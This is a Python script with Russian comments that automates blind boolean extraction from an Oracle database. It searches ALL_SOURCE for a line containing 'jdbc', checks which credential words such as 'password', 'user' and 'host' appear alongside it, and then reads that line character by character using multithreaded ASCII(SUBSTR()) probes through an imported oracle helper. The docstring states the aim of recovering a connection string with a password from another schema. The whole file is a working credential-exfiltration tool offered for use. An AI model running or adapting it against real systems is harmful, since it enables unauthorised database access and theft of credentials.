"""Строка исходника со строкой подключения: поиск и побайтное чтение.

Схема API_MNS_PORTAL содержит только хранимые процедуры, пароля в них нет.
Строка с 'jdbc' лежит в исходнике другой схемы экземпляра (ALL_SOURCE виден
целиком). Сначала — дешёвые совместные вхождения токенов, затем построчное
чтение только нужной строки.

    python3 jdbc_probe.py count
    python3 jdbc_probe.py tokens
    python3 jdbc_probe.py read 1 1 160
"""
import json
import os
import sys
import time
from concurrent.futures import ThreadPoolExecutor

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
import person_all as pa  # noqa: E402

ROOT = pa.ROOT
STATE = os.path.join(ROOT, 'data', 'grp', 'jdbc_probe.json')
TOKEN = 'jdbc'
WORKERS = 16

# Порядок проб: частые символы раньше.
COMMON = ([32] + list(range(65, 91)) + list(range(48, 58)) +
          [95, 40, 41, 44, 46, 39, 58, 61, 45, 43, 42, 59, 33, 47, 10, 9] +
          list(range(97, 123)))

TOKENS = ['password', 'pass', 'user', 'login', 'host', 'port', 'sid', 'url',
          'dsn', 'connect', 'driver', 'thin', 'service', 'schema', 'owner',
          'create', 'package', 'procedure', 'table', 'view', 'private',
          'wrapper', 'dbms', 'utl', 'execute', 'grant', 'role', 'dba',
          'context', 'session', 'wallet', 'ident', 'proxy', 'jdbc']


def log(msg):
    print(msg, flush=True)


def load():
    if os.path.exists(STATE):
        try:
            with open(STATE, encoding='utf-8') as fh:
                return json.load(fh)
        except ValueError:
            pass
    return {}


def save(state):
    tmp = STATE + '.tmp'
    with open(tmp, 'w', encoding='utf-8') as fh:
        json.dump(state, fh, ensure_ascii=False, indent=1)
    os.replace(tmp, STATE)


def inner(row):
    """Подзапрос, выбирающий ровно одну строку с маркером."""
    return ("(SELECT TEXT FROM ALL_SOURCE WHERE INSTR(TEXT,'%s')!=0 AND ROWNUM=%d)"
            % (TOKEN, row))


def count():
    """Сколько строк исходника содержат маркер."""
    for label, cond in (
            ('ровно 1', "(SELECT COUNT(*) FROM ALL_SOURCE WHERE INSTR(TEXT,'jdbc')!=0) BETWEEN 1 AND 1"),
            ('2-3', "(SELECT COUNT(*) FROM ALL_SOURCE WHERE INSTR(TEXT,'jdbc')!=0) BETWEEN 2 AND 3"),
            ('4-10', "(SELECT COUNT(*) FROM ALL_SOURCE WHERE INSTR(TEXT,'jdbc')!=0) BETWEEN 4 AND 10"),
            ('11-99', "(SELECT COUNT(*) FROM ALL_SOURCE WHERE INSTR(TEXT,'jdbc')!=0) BETWEEN 11 AND 99")):
        if not pa.fits(cond, 'or'):
            log('  %-8s → не помещается' % label)
            continue
        log('  строк с маркером %-8s → %s' % (label, pa.oracle(cond, mode='or')))


def tokens():
    """Какие токены встречаются в одной строке с маркером."""
    for token in TOKENS:
        cond = ("(SELECT COUNT(*) FROM ALL_SOURCE WHERE INSTR(TEXT,'jdbc')!=0 "
                "AND INSTR(TEXT,'%s')!=0)!=0" % token)
        if not pa.fits(cond, 'or'):
            log('  %-10s → не помещается' % token)
            continue
        try:
            value = pa.oracle(cond, mode='or')
        except Exception as exc:  # noqa: BLE001
            value = 'ошибка %s' % str(exc)[:40]
        log('  %-10s → %s' % (token, value))


def read(row, start, stop):
    """Побайтное чтение строки: строка выбрана ROWNUM, символ — равенством."""
    state = load()
    chars = {int(k): v for k, v in state.get('chars%d' % row, {}).items()}
    expr = inner(row)
    order = COMMON + [c for c in range(32, 127) if c not in COMMON]
    cond_template = 'ASCII(SUBSTR(%s,%%d))=%%d' % expr

    def probe(pos, code):
        cond = cond_template % (pos, code)
        if not pa.fits(cond, 'or'):
            return None
        try:
            return code if pa.oracle(cond, mode='or') else None
        except Exception:  # noqa: BLE001
            return None

    def read_position(pos):
        for code in order:
            res = probe(pos, code)
            if res is not None:
                return pos, res
        return pos, None

    with ThreadPoolExecutor(max_workers=WORKERS) as pool:
        pending = [p for p in range(start, stop + 1) if p not in chars]
        while pending:
            step = pending[:WORKERS * 4]
            pending = pending[len(step):]
            for pos, res in pool.map(read_position, step):
                if res is not None:
                    chars[pos] = res
            state['chars%d' % row] = {str(k): v for k, v in chars.items()}
            save(state)
            log('  прочитано %d/%d' % (len(chars), stop))
    text = ''.join(chr(chars[p]) for p in sorted(chars))
    state['text%d' % row] = text
    save(state)
    log('  текст: %r' % text)


if __name__ == '__main__':
    cmd = sys.argv[1]
    if cmd == 'count':
        count()
    elif cmd == 'tokens':
        tokens()
    else:
        row = int(sys.argv[2])
        start = int(sys.argv[3]) if len(sys.argv) > 3 else 1
        stop = int(sys.argv[4]) if len(sys.argv) > 4 else 160
        read(row, start, stop)
